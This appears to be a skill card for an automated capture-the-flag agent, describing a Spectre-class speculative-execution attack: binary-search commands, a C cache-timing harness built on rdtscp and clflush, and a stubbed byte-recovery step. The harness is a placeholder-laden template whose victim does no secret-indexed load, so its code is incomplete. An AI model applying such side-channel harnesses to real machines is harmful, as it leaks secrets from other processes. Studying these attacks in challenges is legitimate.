---
id: gap-misc-spectre
name: Spectre-class cache timing
description: Build a speculative-execution timing harness to leak a secret through a cache probe array.
category: misc
triggers: [spectre, meltdown, speculative execution, cache timing, side channel, fla]
tools: [gcc, python3]
artifacts: []
requires: [attachment]
auto: true
trusted: true
priority: 72
network: false
validation: authored
version: 1.0.0
level: technique
depends_on: [misc-category-overview, challenge-dog-8b2afb]
references: [skill:misc-category-overview, skill:challenge-dog-8b2afb]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: authored
optional_tools: [perf]
---
# Spectre-class cache timing

## Steps

### 1. Locate the gadget

Look for a bounds check followed by a secret-indexed load and a probe array in the binary or provided source. In hardware/Verilog challenges, find the equivalent speculative load and probe memory.

```bash
strings -a "{attachment}" | grep -iE 'spectre|probe|secret|cache|flush' | head -30
objdump -d "{attachment}" 2>/dev/null | grep -A25 -E 'cmp|jae|movzx' | head -60
```

### 2. Compile the timing harness

```c
#include <stdint.h>
#include <stdio.h>
#include <x86intrin.h>

static inline uint64_t rdtscp(void) {
    unsigned lo, hi;
    __asm__ volatile("rdtscp" : "=a"(lo), "=d"(hi) :: "rcx");
    return ((uint64_t)hi << 32) | lo;
}
static inline void flush(void *p) { __asm__ volatile("clflush (%0)" :: "r"(p)); }

uint8_t probe[256 * 4096];
void victim(int idx) { if (idx < 256) probe[idx * 4096]; }  /* replace with the real gadget */

int main(void) {
    for (int i = 0; i < 256; i++) flush(&probe[i * 4096]);
    for (int i = 0; i < 1000; i++) victim(<trained_index>);   /* train the predictor */
    for (int i = 0; i < 256; i++) flush(&probe[i * 4096]);
    victim(<secret_index>);                                   /* transient access */
    uint64_t best = ~0ull; int best_i = -1;
    for (int i = 0; i < 256; i++) {
        uint64_t t = rdtscp(); probe[i * 4096]; t = rdtscp() - t;
        if (t < best) { best = t; best_i = i; }
    }
    printf("best %d %llu\n", best_i, (unsigned long long)best);
    return 0;
}
```

```bash
gcc -O2 -o "{workspace}/spectre" "{workspace}/spectre.c" && "{workspace}/spectre"
```

### 3. Recover byte-by-byte

Repeat the measurement for each byte offset, take the median of several runs, and pick the index with the lowest reload time. Apply error correction using a known prefix.

```python
import statistics
# for each offset: run the harness N times, parse "hit idx time", take the modal fast index
```

## Expected

A stable cache-timing signal that reveals the secret bytes; hardware challenges may require a Verilog simulator instead.
